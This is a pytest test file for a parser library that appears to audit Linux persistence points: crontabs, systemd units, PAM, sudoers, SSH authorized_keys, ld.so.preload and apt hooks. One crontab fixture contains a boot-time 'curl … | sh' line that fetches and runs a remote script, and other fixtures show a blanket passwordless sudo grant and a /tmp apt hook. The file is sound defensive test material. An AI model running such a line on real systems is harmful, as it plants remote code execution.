from __future__ import annotations

import base64
import hashlib

import pytest
from hypothesis import given, settings
from hypothesis import strategies as st

from debledger.parsers import (
    config_kind,
    parse_apt_conf,
    parse_authorized_keys,
    parse_crontab,
    parse_ld_preload,
    parse_pam,
    parse_sudoers,
    parse_unit,
    rc_additions,
    resolve_pam_module,
    resolve_units,
    ssh_fingerprint,
)
from debledger.snapshot import load_snapshot, refresh_manifest


def test_system_crontab_has_user_and_schedule():
    jobs = parse_crontab(
        "SHELL=/bin/sh\n# comment\n17 *\t* * *\troot    cd / && run-parts /etc/cron.hourly\n",
        system=True,
    )
    assert [(j.line, j.schedule, j.user, j.command) for j in jobs] == [
        (3, "17 * * * *", "root", "cd / && run-parts /etc/cron.hourly")
    ]


def test_reboot_schedule_in_user_crontab():
    jobs = parse_crontab(
        "@reboot curl -fsS http://x/u.sh | sh\n", system=False, default_user="www-data"
    )
    assert [(j.schedule, j.user, j.command) for j in jobs] == [
        ("@reboot", "www-data", "curl -fsS http://x/u.sh | sh")
    ]


def test_crontab_environment_lines_are_not_jobs():
    assert parse_crontab("MAILTO=ops@example.com\nPATH=/usr/bin\n", system=True) == []


def test_unit_exec_directives_and_prefixes():
    unit = parse_unit(
        "[Unit]\nDescription=x\n[Service]\nExecStartPre=-/usr/bin/true\n"
        "ExecStart=!!/opt/app/run --a \\\n  --b\nExecStop=/bin/false\n"
        "[Install]\nWantedBy=multi-user.target graphical.target\n",
        "/etc/systemd/system/x.service",
    )
    assert unit.name == "x.service"
    assert [(e.directive, e.command, e.line) for e in unit.execs] == [
        ("ExecStartPre", "/usr/bin/true", 4),
        ("ExecStart", "/opt/app/run --a --b", 5),
    ]
    assert unit.wanted_by == ["multi-user.target", "graphical.target"]


def test_etc_unit_takes_precedence_over_packaged_unit(host_copy):
    root = host_copy()
    (root / "files/etc/systemd/system").mkdir(parents=True, exist_ok=True)
    (root / "files/etc/systemd/system/cron.service").write_text("[Service]\nExecStart=/bin/true\n")
    refresh_manifest(root)
    with load_snapshot(root) as snap:
        resolution = resolve_units(snap)["cron.service"]
    assert resolution.effective == "/etc/systemd/system/cron.service"
    assert resolution.shadowed == ["/lib/systemd/system/cron.service"]


def test_pam_lines_with_bracket_controls_and_includes():
    lines = parse_pam(
        "# c\n@include common-auth\nauth [success=1 default=ignore] pam_unix.so nullok\n"
        "-session optional pam_systemd.so\nauth substack other\n"
    )
    assert [(p.line, p.type, p.control, p.module, p.args) for p in lines] == [
        (3, "auth", "[success=1 default=ignore]", "pam_unix.so", "nullok"),
        (4, "session", "optional", "pam_systemd.so", ""),
    ]


def test_pam_module_resolves_to_a_collected_file(web03):
    assert (
        resolve_pam_module(web03, "pam_unix2.so")
        == "/usr/lib/x86_64-linux-gnu/security/pam_unix2.so"
    )
    assert resolve_pam_module(web03, "pam_missing.so") is None


def test_sudoers_nopasswd_forms():
    entries = parse_sudoers(
        "Defaults env_reset\nroot ALL=(ALL:ALL) ALL\n"
        "svc ALL=(ALL) NOPASSWD: ALL\n"
        "ops web1=(root) NOPASSWD: /bin/systemctl restart app, /bin/journalctl\n"
        "@includedir /etc/sudoers.d\n"
    )
    summary = [(e.who, e.nopasswd, e.command) for e in entries]
    assert summary == [
        ("root", False, "ALL"),
        ("svc", True, "ALL"),
        ("ops", True, "/bin/systemctl restart app"),
        ("ops", True, "/bin/journalctl"),
    ]
    assert entries[1].all_commands and not entries[2].all_commands


def test_authorized_keys_options_with_quoted_commas():
    blob = base64.b64encode(b"\x00\x00\x00\x0bssh-ed25519\x00\x00\x00\x04abcd").decode()
    line = (
        'command="echo a,b",from="10.0.0.0/8,192.168.0.0/16",no-pty '
        f"ssh-ed25519 {blob} user@host extra words\n"
    )
    (key,) = parse_authorized_keys(line)
    assert key.options == {
        "command": "echo a,b",
        "from": "10.0.0.0/8,192.168.0.0/16",
        "no-pty": "",
    }
    assert key.key_type == "ssh-ed25519"
    assert key.comment == "user@host extra words"
    expected = base64.b64encode(hashlib.sha256(base64.b64decode(blob)).digest()).decode()
    assert key.fingerprint == "SHA256:" + expected.rstrip("=")


def test_authorized_keys_without_options_and_bad_base64():
    keys = parse_authorized_keys("# c\nssh-rsa AAAA!!!! me\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5 x\n")
    assert [k.fingerprint == "SHA256:invalid" for k in keys] == [True, False]
    assert keys[0].options == {}


@settings(max_examples=40, deadline=None)
@given(st.binary(min_size=1, max_size=64))
def test_fingerprint_is_unpadded_sha256(blob):
    fingerprint = ssh_fingerprint(base64.b64encode(blob).decode())
    assert fingerprint.startswith("SHA256:") and "=" not in fingerprint
    digest = base64.b64decode(fingerprint[7:] + "=")
    assert digest == hashlib.sha256(blob).digest()


def test_ld_so_preload_entries():
    entries = parse_ld_preload("# note\n/usr/lib/a.so /usr/lib/b.so\n/usr/lib/c.so:/usr/lib/d.so\n")
    assert [(e.line, e.path) for e in entries] == [
        (2, "/usr/lib/a.so"),
        (2, "/usr/lib/b.so"),
        (3, "/usr/lib/c.so"),
        (3, "/usr/lib/d.so"),
    ]


def test_rc_additions_ignore_the_stock_skeleton():
    skeleton = "# stock\nHISTSIZE=1000\nshopt -s histappend\n"
    user = skeleton + "alias ll='ls -l'\n\nexport PATH=$PATH:/opt/bin\n"
    assert [(a.line, a.text) for a in rc_additions(user, skeleton)] == [
        (4, "alias ll='ls -l'"),
        (6, "export PATH=$PATH:/opt/bin"),
    ]
    assert len(rc_additions(user, None)) == 4


def test_apt_pre_invoke_hooks_with_line_numbers():
    text = (
        '// comment\nAPT::Update::Pre-Invoke { "/usr/bin/a"; "b -c"; };\n'
        '# DPkg::Pre-Invoke { "ignored"; };\n'
        'DPkg::Post-Invoke {\n  "/tmp/x";\n};\n'
        'APT::Update::Pre-Invoke:: "/usr/bin/list-style";\n'
        'APT::Get::Assume-Yes "true";\n'
    )
    hooks = parse_apt_conf(text)
    assert [(h.line, h.option, h.command) for h in hooks] == [
        (2, "APT::Update::Pre-Invoke", "/usr/bin/a"),
        (2, "APT::Update::Pre-Invoke", "b -c"),
        (5, "DPkg::Post-Invoke", "/tmp/x"),
        (7, "APT::Update::Pre-Invoke", "/usr/bin/list-style"),
    ]


@pytest.mark.parametrize(
    ("path", "kind"),
    [
        ("/etc/crontab", "cron-system"),
        ("/etc/cron.d/backup", "cron-system"),
        ("/var/spool/cron/crontabs/root", "cron-user"),
        ("/etc/systemd/system/app.service", "systemd"),
        ("/lib/systemd/system/ssh.service", "systemd"),
        ("/etc/pam.d/sshd", "pam"),
        ("/etc/sudoers.d/90-x", "sudoers"),
        ("/home/bob/.ssh/authorized_keys", "authorized-keys"),
        ("/root/.ssh/authorized_keys", "authorized-keys"),
        ("/etc/ld.so.preload", "ld-preload"),
        ("/etc/profile.d/x.sh", "shell-script"),
        ("/root/.bashrc", "shell-rc"),
        ("/etc/apt/apt.conf.d/10x", "apt-conf"),
        ("/etc/pam.d/sshd.dpkg-dist", None),
        ("/usr/bin/ls", None),
    ],
)
def test_config_kind_dispatch(path, kind):
    assert config_kind(path) == kind
